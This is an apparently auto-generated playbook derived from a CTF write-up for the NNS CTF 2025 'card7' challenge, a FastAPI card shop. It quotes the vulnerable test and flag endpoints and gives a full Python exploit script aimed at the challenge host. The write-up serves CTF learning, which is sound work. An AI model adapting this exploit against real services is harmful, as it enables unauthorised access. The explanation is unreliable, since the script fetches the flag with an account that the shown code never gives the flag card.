# card7

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-969CB850C8132C4F`
> Repository: norske-nokkelsnikere/nns-ctf-2025
> Original path: writeups/misc/card7/Davidslingshot/README.md
> Source: https://github.com/norske-nokkelsnikere/nns-ctf-2025/blob/809215777309f17e658dcace45992410ed3f9883/writeups/misc/card7/Davidslingshot/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Nns CTF 2025
**Difficulty:** 

## Description

Looking at the source code (card7/init.py), we see that the application is a FastAPI app simulating a card shop. Each account starts with some balance and owns a few “cards”. You can buy cards (if you have enough balance). You can also test a card for free — but only for 5 seconds. After that, the card is revoked. The critical function is this: What it does: When you “test” a card, it sets is_testing_card = True. It gives you the card temporarily (account.cards.append(card_id)). After 5 seconds, it removes the card. Now, check the flag endpoint:

## Concept

The app only sets account.is_testing_card for one user, not globally. The logic should have been something like: Instead, it checks only the requester’s account. This creates a race condition / scope validation bug: One account can hold the flag card in testing mode. Another account can then call /flag and pass validation.

## Objective

Reproduce the documented solution for card7 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Understanding the Backend
- 1. Understanding the Backend (command 2)
- 2. Vulnerability: **Incorrect Scope of Validation
- 4. Exploit Script

## Tools

python

## Phases

### analysis: 1. Understanding the Backend

Looking at the source code (card7/init.py), we see that the application is a FastAPI app simulating a card shop. Each account starts with some balance and owns a few “cards”. You can buy cards (if you have enough balance). You can also test a card for free — but only for 5 seconds. After that, the card is revoked. The critical function is this: What it does: When you “test” a card, it sets is_testing_card = True. It gives you the card temporarily (account.cards.append(card_id)). After 5 seconds,

```python
@app.post("/cards/{card_id}/test")
async def test_card(card_id: CardId, token: <REDACTED_SECRET>
    account = ACCOUNTS[token]

    if account.is_testing_card:
        return JSONResponse({"detail": "already testing something else"}, status_code=400)
    if card_id in account.cards:
        return JSONResponse({"detail": "you already own this"}, status_code=400)

    account.is_testing_card = True
    account.cards.append(card_id)

    async def revoke_test_card():
        await asyncio.sleep(5)
        account.cards.remove(card_id)
        account.is_testing_card = False
    asyncio.create_task(revoke_test_card())
```

**Expected:** we see that the application is a FastAPI app simulating a card shop.

### analysis: 1. Understanding the Backend (command 2)

Looking at the source code (card7/init.py), we see that the application is a FastAPI app simulating a card shop. Each account starts with some balance and owns a few “cards”. You can buy cards (if you have enough balance). You can also test a card for free — but only for 5 seconds. After that, the card is revoked. The critical function is this: What it does: When you “test” a card, it sets is_testing_card = True. It gives you the card temporarily (account.cards.append(card_id)). After 5 seconds,

```python
@app.get("/flag")
async def get_flag(token: <REDACTED_SECRET>
    account = ACCOUNTS[token]
    if account.is_testing_card:
        return JSONResponse({"detail": "nice try :)"}, status_code=400)

    if not CardId.FLAG in account.cards:
        return JSONResponse({"detail": "get the flag first :)"}, status_code=400)

    return FLAG
```

**Expected:** we see that the application is a FastAPI app simulating a card shop.

### analysis: 2. Vulnerability: **Incorrect Scope of Validation**

The app only sets account.is_testing_card for one user, not globally. The logic should have been something like: Instead, it checks only the requester’s account. This creates a race condition / scope validation bug: One account can hold the flag card in testing mode. Another account can then call /flag and pass validation.

```python
# (hypothetical fix)
if any(acc.is_testing_card for acc in ACCOUNTS.values()):
    block request
```

### exploitation: 4. Exploit Script

Here’s a Python script to automate the exploit:

```python
import requests
import json
import time

BASE_URL = "https://5f9e0fba-64bb-42e3-80d8-9b3b2d28b1ee.chall.nnsc.tf"

def create_account():
    """Creates a new account and returns its token."""
    print("Creating a new account...")
    response = requests.post(f"{BASE_URL}/accounts/@me")
    if response.status_code != 200:
        print(f"Failed to create account. Status code: {response.status_code}")
        return None
    token = <REDACTED_SECRET>"token")
    print(f"Account created with token: <REDACTED_SECRET>")
    return token

def test_card(token: str, card_id: str):
    """Tests a card with the given token."""
    print(f"Attempting to test card '{card_id}'...")
    response = requests.post(
        f"{BASE_URL}/cards/{card_id}/test",
        headers={"Token": token}
    )
    if response.status_code != 200:
        print(f"Test failed with status code {response.status_code}: {response.text}")
    else:
        print("Card test initiated successfully.")

def get_flag(token: <REDACTED_SECRET>
    """Attempts to retrieve the flag with the given token."""
    print("Attempting to get the flag...")
    response = requests.get(
        f"{BASE_URL}/flag",
        headers={"Token": token}
    )
    if response.status_code == 200:
        print("\nExploit successful! Flag retrieved:")
        print(response.text)
    else:
        print(f"\nFailed to get flag. Status code: {response.status_code}")
        print(f"Response: {response.text}")

def main():
    print("Starting race condition exploit.")

    # Step 1: Use the provided main account token
    main_token = "ac6f5a8da316c8012ca67e03544bbfa73fe6b2ff33796e26a8d7d8ecd30fb97e"
    print(f"Using provided main account token: <REDACTED_SECRET>")

    # Step 2: Create a test account
    test_token = create_account()
    if not test_token:
        return

    # Step 3: Use the test account to "test" the flag
    test_card(test_token, "flag")

    print("Waiting a moment to ensure the server processed the test request...")
    time.sleep(0.5)

    # Step 4: Use the main account to get the flag
    get_flag(main_token)

if __name__ == "__main__":
    main()
```

### analysis: 5. Key Takeaway

The backend mistakenly scoped the is_testing_card check per account, not globally. This allowed a “helper” account to put the system in a testing state while another account bypassed the restriction. Classic example of authorization logic bug + race timing.

## Source

- Repository: `norske-nokkelsnikere/nns-ctf-2025`
- Path: `writeups/misc/card7/Davidslingshot/README.md`
- Commit: `809215777309f17e658dcace45992410ed3f9883`
- URL: https://github.com/norske-nokkelsnikere/nns-ctf-2025/blob/809215777309f17e658dcace45992410ed3f9883/writeups/misc/card7/Davidslingshot/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
